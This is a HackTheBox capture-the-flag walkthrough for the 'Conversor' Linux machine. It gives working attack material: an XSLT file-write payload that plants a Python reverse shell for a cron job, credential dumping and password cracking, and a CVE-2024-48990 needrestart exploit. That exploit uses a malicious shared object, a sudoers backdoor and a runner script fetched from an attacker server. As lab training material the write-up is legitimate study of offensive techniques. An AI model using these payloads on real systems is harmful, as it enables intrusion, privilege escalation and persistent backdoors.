# <div align="center">[Conversor - HackTheBox writeup](https://www.hackthebox.com/machines/conversor)</div>

<div align="center">A Linux machine where I turn an nmap XML conversion feature into server side XSLT code execution, then escalate through cracked credentials and a vulnerable needrestart to reach root.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Conversor" width="500" /></p>

## Initial reconnaissance

I started with a quick service/version scan to see which ports were exposed and which services were running:

```
nmap -sV -sC 10.10.11.92
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 01:74:26:39:47:bc:6a:e2:cb:12:8b:71:84:9c:f8:5a (ECDSA)
|_  256 3a:16:90:dc:74:d8:e3:c4:51:36:e2:08:06:26:17:ee (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Did not follow redirect to http://conversor.htb/
Service Info: Host: conversor.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

From that output I noted two open ports and the corresponding services:

- `22/tcp` ssh (OpenSSH 8.9p1)
- `80/tcp` http (Apache/2.4.52)

## Updating `/etc/hosts`

Because the HTTP server redirects to a host name (`conversor.htb`)

```
echo "10.10.11.92 conversor.htb" | sudo tee -a /etc/hosts
```

With the host entry added, I could browse to `http://conversor.htb` and run host-aware tools without DNS issues.

## Web enumeration

I opened the web site in the browser. The site initially showed a default login page with an option to register. I registered a new account and logged in to see what functionality was available.

<p align="center"><img src="images/02-login-register.png" alt="Login and register page" /></p>

After logging in I landed on a page that appeared to describe conversion functionality, the project was intended to convert **nmap XML scan** output into a visual analysis. The UI provided an option to download a template and upload scan results. That immediately flagged a potential file-handling feature worth enumerating safely.

<p align="center"><img src="images/03-dashboard.png" alt="Conversion functionality page" /></p>

To validate the workflow I downloaded the provided template and ran my own scan against the target IP to generate an XML file. The command I used was:

```
nmap -sC -sV 10.10.11.92 -oX Conversor
```

I uploaded both the downloaded template and my generated `Conversor` XML file through the web interface.

<p align="center"><img src="images/04-upload-template.png" alt="Uploading template and XML file" /></p>

When I inspected the uploaded template and the resulting output, the application returned a link (or processing result) that hinted at server-side XSLT/XSL processing of the uploaded XML. That suggested the app was taking the uploaded XML and transforming it with a server-side XSLT template behavior

<p align="center"><img src="images/05-xslt-result.png" alt="XSLT processing result" /></p>

## Exploitation

While the app accepted file uploads, I hunted for hidden endpoints to learn how uploads and conversions were handled. I ran a quick directory scan:

```
dirsearch -u 10.10.11.92
```

<p align="center"><img src="images/06-dirsearch.png" alt="dirsearch output" /></p>

The scan revealed an `/about` page, and that page included a link to download the full application source.

<p align="center"><img src="images/07-about-source.png" alt="About page with source download" /></p>

I immediately downloaded `source_code.tar.gz` and extracted it locally to inspect the implementation instead of guessing behavior from traffic:

```
tar -xvf source_code.tar.gz
```

<p align="center"><img src="images/08-tar-extract.png" alt="Extracting source code archive" /></p>

I found `install.md` and confirmed the app is a Python/Flask service (runnable with `python3 app.py` or under Apache/WSGI), so the web process likely runs as `www-data`. Crucially, a cron job executes every `*.py` in `/var/www/conversor.htb/scripts/` every minute dropping a script there (or creating a writable symlink) yields code execution as `www-data`. Uploads are auto-deleted after 60 minutes, so timing is critical.

## Reverse shell

The XSLT engine can write files, and the cron job that executes `*.py` inside `/var/www/conversor.htb/scripts/` every minute makes this a reliable entry point. Writing `shell.py` into that directory gives a working foothold as soon as cron runs.

I created a basic XML file (`test.xml`):

```
nano test.xml
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<catalog>
  <cd>
    <title>Test</title>
    <artist>death</artist>
    <company>xyz Company</company>
    <price>1</price>
    <year>2300</year>
  </cd>
</catalog>
```

Then I wrote the XSLT payload (`test.xslt`) with my IP and port:

```
nano test.xslt
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:exploit="http://exslt.org/common"
 extension-element-prefixes="exploit"
 version="1.0">
  <xsl:template match="/">
    <exploit:document href="/var/www/conversor.htb/scripts/shell.py" method="text">
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.10.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")
    </exploit:document>
  </xsl:template>
</xsl:stylesheet>
```

I started my listener:

```
rlwrap nc -lnvp 4444
```

- Upload **both** `test.xml` and `test.xslt` via the app's upload/convert flow, then click the generated conversion link to trigger the XSLT processor.
- When cron executes `shell.py` in `/var/www/conversor.htb/scripts/`, your listener should receive the shell.

<p align="center"><img src="images/09-upload-payload.png" alt="Uploading XML and XSLT payload" /></p>

As I clicked the generated link, I got a shell.

<p align="center"><img src="images/10-shell.png" alt="Reverse shell received" /></p>

## Privilege Escalation

After gaining a foothold as **www-data**, I moved quickly to stabilize the shell and start digging for a privilege escalation path. First thing, I spawned a proper TTY to make the session usable:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Once the shell felt stable, I navigated into the web root to understand the application layout:

```
cd /var/www/conversor.htb
ls -la
```

I saw the expected structure: `app.py`, `app.wsgi`, `instance`, `scripts`, `static`, `templates`, and `uploads`.

The `instance` folder stood out because Flask commonly stores databases and runtime data there. I stepped inside and checked the SQLite database:

```
cd instance
sqlite3 ./users.db "SELECT * FROM users;"
```

The output returned several user entries in the format `id | username | password_hash`, and one of them was **fismathack**.

<p align="center"><img src="images/11-sqlite-users.png" alt="SQLite users table" /></p>

Seeing password hashes, I exported the relevant hash and cracked it using an online cracking resource CrackStation to recover plaintext passwords.

<p align="center"><img src="images/12-crackstation.png" alt="CrackStation cracking the hash" /></p>

The `fismathack` hash resolved to:

```
Keepmesafeandwarm
```

With credentials in hand I authenticated over SSH to the box:

```
ssh fismathack@10.10.10.10
  # password: Keepmesafeandwarm
```

After logging in as `fismathack` I captured the user flag:

## Privillage Escalation to root

I ran **sudo -l** to see the allowed commands.

<p align="center"><img src="images/13-sudo-l.png" alt="sudo -l output" /></p>

After some research, I realised there was a known vulnerability behind it.

I found references pointing to **needrestart**, a daemon-restart utility, and confirmed it was installed on the system.

Then I came across the privilege escalation for **CVE-2024-48990**, which affects needrestart versions below 3.8 and allows local privilege escalation.

I moved to _/tmp_ and verified the installed version:

```
cd /tmp
/usr/sbin/needrestart -v
```

<p align="center"><img src="images/14-needrestart-version.png" alt="needrestart version check" /></p>

The output confirmed it was **3.7-a**, which is vulnerable. The exploit relies on loading a malicious shared object through Python's import mechanism and letting needrestart scan it.

I began by creating the malicious shared object on my attacker machine:

```
nano lib.c
```

```c
/* lib.c - Our malicious shared object */
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>
static void a() __attribute__((constructor));
void a() {
    if(geteuid() == 0) {
        setuid(0);
        setgid(0);
        const char *shell = "cp /bin/sh /tmp/poc; "
                            "chmod u+s /tmp/poc; "
                            "grep -qxF 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' /etc/sudoers || "
                            "echo 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' >> /etc/sudoers";
        system(shell);
    }
}
```

I compiled it into a 64-bit shared object:

```
gcc -shared -fPIC -o __init__.so lib.c
```

Then I created a script to automate the whole process:

```
nano runner.sh
```

```bash
#!/bin/bash
set -e
cd /tmp
mkdir -p malicious/importlib
curl http://<IP>:8000/__init__.so -o /tmp/malicious/importlib/__init__.so
cat << 'EOF' > /tmp/malicious/e.py
import time
import os

while True:
    try:
        import importlib
    except:
        pass
     if os.path.exists("/tmp/poc"):
        print("Got shell!, delete traces in /tmp/poc, /tmp/malicious")
         os.system("sudo /tmp/poc -p")
        break
    time.sleep(1)
EOF
echo "Bait process is running. Trigger 'sudo /usr/sbin/needrestart' in another shell."
cd /tmp/malicious; PYTHONPATH="$PWD" python3 e.py 2>/dev/null
```

I hosted my compiled shared object with a Python server:

```
python3 -m http.server 8000
```

On the target machine, I downloaded the runner:

```
cd /tmp
wget http://<IP>:8000/runner.sh
chmod +x runner.sh
./runner.sh
```

<p align="center"><img src="images/15-runner-running.png" alt="runner.sh bait process running" /></p>

To trigger the exploit, I opened another SSH session as **fismathack** and ran:

```
sudo /usr/sbin/needrestart
```

<p align="center"><img src="images/16-needrestart-trigger.png" alt="Triggering needrestart" /></p>

This immediately triggered the malicious library, giving me a root shell and access to the root flag.

I stabilised the session with:

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

## Capturing the Root flag

<p align="center"><img src="images/17-root-flag.png" alt="Root flag captured" /></p>

## Conclusion

Wrapping up this journey through the _conversor_ HTB machine, the entire flow felt smooth and rewarding. I moved from initial web enumeration to reviewing the application source, pivoted into the XSLT upload workflow for a foothold, escalated to www-data, and finally pushed through a clean privilege escalation using the vulnerable needrestart version. Each phase built naturally on the one before it, making this box a solid mix of reconnaissance, source-code analysis, and real exploit chaining. It's the kind of challenge that keeps my skills sharp and reminds me why I enjoy tackling Linux-based HackTheBox machines.

> **Thanks for reading this walkthrough. I hope you found it useful, clear, and enjoyable.**
